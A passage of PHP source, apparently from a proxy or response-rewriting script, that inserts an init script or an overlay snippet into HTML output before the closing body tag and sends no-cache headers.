            $responseText = $initScript . $responseText;
        }
    } else {
        $snippet = buildTopLevelOverlaySnippet();
        if (preg_match('/<\/body>/i', $responseText)) {
            $rBody = preg_replace('/<\/body>/i', $snippet . '</body>', $responseText, 1);
            $responseText = ($rBody !== null) ? $rBody : ($responseText . $snippet);
        } else {
            $responseText .= $snippet;
        }
    }
    header('Cache-Control: no-store, no-cache, must-revalidate', true);
    header('X-LiteSpeed-Cache-Control: no-cache', true);
    echo $responseText;
    exit;
}

echo $responseText;
